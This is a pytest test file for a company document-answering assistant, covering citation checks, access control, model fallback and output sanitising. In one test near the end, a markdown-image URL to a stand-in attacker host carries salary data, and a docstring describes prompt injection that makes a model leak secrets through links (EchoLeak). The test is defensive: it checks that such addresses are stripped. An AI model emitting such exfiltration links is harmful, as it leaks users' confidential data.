import asyncio

import httpx
import numpy as np
import pytest

from company_assistant.answer import (
    ChatModel,
    Fallback,
    ModelError,
    Source,
    as_plain_text,
    check,
    missing,
)
from company_assistant.app import models
from company_assistant.assistant import Assistant
from test_library import folder, library  # noqa: F401

SOURCES = [
    Source(1, "Limits", "confluence", "2026-01-02", "The limit is 10 MiB per file on dp-132-usw."),
    Source(2, "Chat", "slack", "", "We raised it to 1,500 requests on 2026-02-03."),
]


@pytest.mark.parametrize(
    "reply",
    [
        "The limit is 10 MiB per file [1].",
        "The limit is 10 MiB per file. [1]",
        "It is 1500 requests [2]. It changed on 2026-02-03 [2].",
        "For the pool dp‑132‑usw the limit is **10 MiB** [1].",
        "Raised on 2026-02-03 to 1500 requests per dp 132 pool [1][2].",
        "The limit is 10 MiB. It holds for each file. [1]",
        "The 10-mebibyte limit stands [1].",
        "The sources do not say who decided this.",
    ],
)
def test_claims_that_stand_in_the_source_pass(reply):
    assert check(reply, "?", SOURCES).supported


@pytest.mark.parametrize(
    ("reply", "problem"),
    [
        ("The limit is 20 MiB [1].", "not in the cited source: 20"),
        ("The limit is 10 MiB [2].", "not in the cited source: 10"),
        ("The limit is 10 MiB [7].", "cites a source that does not exist"),
        ("The limit is 10 MiB.", "states facts without a source: 10"),
        ("The limit is 1 MiB [1].", "not in the cited source: 1"),
        ("The limit is 1,500. It holds per file [1].", "not in the cited source: 1,500"),
        ("The limit is 10 MiB.\nIt holds per file [1].", "states facts without a source: 10"),
        ("The limit holds for a 7-day window [1].", "not in the cited source: 7"),
        ("It runs on dp-133-usw [1].", "not in the cited source: dp-133-usw"),
    ],
)
def test_claims_without_evidence_are_named(reply, problem):
    assert [c.problem for c in check(reply, "?", SOURCES).claims if c.problem] == [problem]


def test_not_found_and_an_empty_reply_are_both_a_decline():
    assert check("NOT_FOUND", "?", SOURCES).declined and check(" ", "?", SOURCES).declined


class Script:
    """Stands in for the model: gives fixed replies and keeps what it was shown."""

    def __init__(self, *replies):
        self.replies, self.seen = list(replies), []

    async def write(self, system, prompt):
        self.seen.append(prompt)
        return self.replies.pop(0)


def ask(library, person, question, *replies, **options):  # noqa: F811
    model = Script(*replies)
    reply = asyncio.run(Assistant(library, model, **options).ask(person, question))
    return reply, model


def test_the_model_never_sees_a_forbidden_document(library):  # noqa: F811
    reply, model = ask(library, "bo_li", "salary level 5 Kim", "[]", "Kim will get 118k [1].")
    assert reply.answer.supported
    assert "118k" in model.seen[1] and "120k" not in "".join(model.seen)


def test_with_nothing_to_read_it_declines_without_calling_the_model(library):  # noqa: F811
    reply, model = ask(library, "cy_ono", "salary of Kim", extra_words=False)
    assert reply.answer.declined and not model.seen


def test_a_failed_check_leads_to_one_repair(library):  # noqa: F811
    wrong, right = "Flights above 700 euro need approval [1].", "Above 500 euro [1]."
    reply, model = ask(library, "cy_ono", "travel policy", "[]", wrong, right)
    assert reply.answer.text == right and "not in the cited source: 700" in model.seen[2]
    reply, model = ask(library, "cy_ono", "travel policy", "[]", wrong, wrong)
    assert not reply.answer.supported and len(model.seen) == 3


def test_text_removed_between_search_and_reading_is_not_shown(library, monkeypatch):  # noqa: F811
    search = library.search

    def then_removed(*args):
        found = search(*args)
        library.remove("a")
        return found

    monkeypatch.setattr(library, "search", then_removed)
    reply, model = ask(library, "cy_ono", "travel policy flights", extra_words=False)
    assert reply.answer.declined and not model.seen


def test_two_people_with_one_question_share_the_words_and_nothing_else(library):
    model = Script('["pay"]', "NOT_FOUND", "NOT_FOUND")
    assistant = Assistant(library, model)

    async def both():
        question = "salary of Kim"
        return await asyncio.gather(
            assistant.ask("ana_diaz", question), assistant.ask("bo_li", question)
        )

    ana, bo = asyncio.run(both())
    assert len(model.seen) == 3
    assert {s.title for s in ana.sources} == {"Salary bands", "Offer for Kim"}
    assert {s.title for s in bo.sources} == {"Offer for Kim"}


def test_the_second_service_answers_when_the_first_is_down():
    def service(status, text):
        body = {"choices": [{"message": {"content": text}}]}
        transport = httpx.MockTransport(lambda request: httpx.Response(status, json=body))
        return ChatModel("http://model", "key", "name", transport)

    down, up = service(429, "no"), service(200, "yes")
    assert asyncio.run(Fallback([down, up]).write("s", "p")) == "yes"
    with pytest.raises(ModelError):
        asyncio.run(Fallback([down, down]).write("s", "p"))


@pytest.mark.parametrize("text", [None, "DETAIL: the upload limit |"])
def test_a_reply_that_was_cut_off_is_an_error_and_not_a_decline(text):
    body = {"choices": [{"message": {"content": text}, "finish_reason": "length"}]}
    transport = httpx.MockTransport(lambda request: httpx.Response(200, json=body))
    with pytest.raises(ModelError):
        asyncio.run(ChatModel("http://model", "key", "name", transport).write("s", "p"))


@pytest.mark.parametrize(
    ("key", "host", "count"), [("gsk_1", "api.groq.com", 3), ("sk-or-1", "openrouter.ai", 3)]
)
def test_the_key_chooses_the_service(monkeypatch, key, host, count):
    for name in ("MODEL_URL", "MODEL_NAME"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("MODEL_KEY", key)
    found = models("MODEL")
    assert len(found) == count and all(m.client.base_url.host == host for m in found)
    monkeypatch.setenv("MODEL_NAME", "a, b")
    monkeypatch.setenv("MODEL_URL", "http://own")
    assert [(m.model, m.client.base_url.host) for m in models("MODEL")] == [
        ("a", "own"),
        ("b", "own"),
    ]


def test_a_failed_repair_keeps_the_marked_answer(library):
    class Breaks(Script):
        async def write(self, system, prompt):
            if not self.replies:
                raise ModelError("limit")
            return await super().write(system, prompt)

    model = Breaks("Flights above 700 euro need approval [1].")
    reply = asyncio.run(Assistant(library, model, extra_words=False).ask("cy_ono", "travel policy"))
    assert reply.answer.claims[0].problem and not reply.answer.declined


def test_a_source_after_the_full_stop_stays_visible():
    answer = check("The limit is 10 MiB. [1] It holds for each file. [1]", "?", SOURCES)
    assert [c.text for c in answer.claims] == [
        "The limit is 10 MiB. [1]",
        "It holds for each file. [1]",
    ]


def test_an_answer_about_another_case_is_dropped():
    said = 'DETAIL: the upload limit | [1] "limit is 10 MiB per file"\n'
    right = said + "ANSWER: The limit is 10 MiB [1]."
    assert check(right, "?", SOURCES).text == "The limit is 10 MiB [1]."
    for proof in ("none", '[2] "limit is 10 MiB per file"', '[1] "for Initech"', '[9] "10 MiB"'):
        other = f"DETAIL: for Initech | {proof}\nANSWER: The limit is 10 MiB [1]."
        answer = check(other, "?", SOURCES)
        assert answer.declined and answer.not_stated == ["for Initech"]
    third = 'DETAIL: per file | [1] "per file"\nDETAIL: for Initech | none\n'
    answer = check(said + third + "ANSWER: It is 10 MiB [1].", "?", SOURCES)
    assert not answer.declined and answer.not_stated == ["for Initech"]
    assert check(said + "ANSWER: NOT_FOUND", "?", SOURCES).declined
    assert check(said + "ANSWER: Source [1] is about files. NOT_FOUND", "?", SOURCES).declined


def test_other_ways_to_cite_and_to_shorten_are_understood():
    answer = check(
        'DETAIL: the upload limit | 【1†L1-L4】 "limit is … 10 MiB per file"\nANSWER: It is 10 MiB【1†L1】.',
        "?",
        SOURCES,
    )
    assert answer.text == "It is 10 MiB[1]."
    assert answer.supported and not answer.not_stated
    wrong = 'DETAIL: the limit | [1] "limit is ... for Initech"\nANSWER: It is 10 MiB [1].'
    assert check(wrong, "?", SOURCES).declined


def test_it_waits_when_all_services_are_over_their_limit():
    slept, answers = [], [429, 200]

    def reply(request):
        body = {"choices": [{"message": {"content": "yes"}}]}
        return httpx.Response(answers.pop(0), json=body, headers={"retry-after": "9"})

    async def sleep(seconds):
        slept.append(seconds)

    model = ChatModel("http://model", "key", "name", httpx.MockTransport(reply))
    assert asyncio.run(Fallback([model], sleep=sleep).write("s", "p")) == "yes"
    assert slept == [10]
    too_large = httpx.Response(413, text="Limit reached: output tokens per minute")
    model.client = httpx.AsyncClient(
        base_url="http://model", transport=httpx.MockTransport(lambda request: too_large)
    )
    with pytest.raises(ModelError) as failed:
        asyncio.run(model.write("s", "p"))
    assert failed.value.wait == 20


def test_it_does_not_wait_longer_than_a_person_would():
    slept = []

    def reply(request):
        return httpx.Response(429, headers={"retry-after": "9"})

    async def sleep(seconds):
        slept.append(seconds)

    model = ChatModel("http://model", "key", "name", httpx.MockTransport(reply))
    with pytest.raises(ModelError):
        asyncio.run(Fallback([model], patience=5, sleep=sleep).write("s", "p"))
    assert slept == []


LINKS = [
    Source(1, "Plan", "slack", "", "See https://wiki.corp/x?a=1 and http://evil.example/p?d= too.")
]


@pytest.mark.parametrize(
    ("reply", "left"),
    [
        ("Read https://wiki.corp/x?a=1. [1]", "Read https://wiki.corp/x?a=1. [1]"),
        ("Done [1]. ![x](http://evil.example/p?d=salary-118k)", "Done [1]. [x]((address removed))"),
        ("Done [1]. ![x](http://evil.example/p?d=)", "Done [1]. [x](http://evil.example/p?d=)"),
        ("Done [1]. WWW.evil.example/118k", "Done [1]. (address removed)"),
    ],
)
def test_an_address_that_no_source_states_is_taken_out(reply, left):
    """A planted order can make the model send secrets away in an address (EchoLeak, CVE-2025-32711)."""
    assert check(reply, "?", LINKS).text == left


def test_a_page_that_draws_markdown_gets_no_links_pictures_or_html():
    text = '![a](http://x) [b](http://x) [c]: http://x <img src="//x"> costs < 5 & [1][2]'
    safe = as_plain_text(text)
    assert not any(bad in safe for bad in ("](", "]:", "![", "<")) and safe.endswith("[1][2]")


@pytest.mark.parametrize(
    ("claim", "source", "lost"),
    [
        ("It took 40 minutes.", "The outage lasted 40 hours.", ["40"]),
        ("Errors rose by 5%.", "The timeout is 5 ms.", ["5"]),
        ("It took 2 hours.", "Down for 120 minutes.", []),
        ("The file has 1.5 GB.", "size: 1500MB", []),
        ("It holds 10,000 tokens.", "a 10k window", []),
        ("It cost $1.2M.", "1,200,000 dollars", []),
        ("Wait 30 minutes.", "wait 30-60 minutes", []),
        ("Keep it 24 hours.", "a 24h window", []),
        ("Keep it 14 days.", "kept for two weeks", []),
        ("Use 8 GPUs.", "8 B200 cards", []),
        ("The goal is 99.9%.", "| uptime | 99.9 |", []),
    ],
)
def test_a_number_counts_with_its_unit(claim, source, lost):
    assert missing(claim, source) == lost


def test_an_answer_without_citations_gets_the_sources_of_its_details():
    steps = 'DETAIL: the pool | [1] "10 MiB per file on dp-132-usw"\nANSWER: '
    good = check(steps + "The limit is 10 MiB. It holds for one pool.", "?", SOURCES)
    assert good.supported and good.text.endswith("one pool. [1]")
    assert [c.cites for c in good.claims] == [[1], [1]]
    # The number stands only in a source that the model did not name.
    assert not check(steps + "The limit is 1,500 requests.", "?", SOURCES).supported


def test_own_citations_are_left_alone():
    steps = 'DETAIL: the pool | [1] "10 MiB per file on dp-132-usw"\nANSWER: '
    answer = check(steps + "It was raised to 1,500 requests [2].", "?", SOURCES)
    assert answer.supported and answer.claims[0].cites == [2]


class Judge:
    """Stands in for the ranking model that says how well a source fits."""

    def __init__(self, score):
        self.score = score

    def scores(self, question, passages):
        return np.array([self.score] * len(passages))


@pytest.mark.parametrize(("score", "loose"), [(2.14, True), (2.15, False), (None, False)])
def test_an_answer_from_a_source_that_hardly_fits_gets_a_warning(library, score, loose):  # noqa: F811
    library.judge = None if score is None else Judge(score)
    reply, _ = ask(library, "bo_li", "salary bands level 5", "[]", "Kim will get 118k [1].")
    assert reply.answer.other_case is loose and reply.answer.fit == score
    assert not reply.answer.declined and "118k" in reply.answer.text  # nothing is taken away
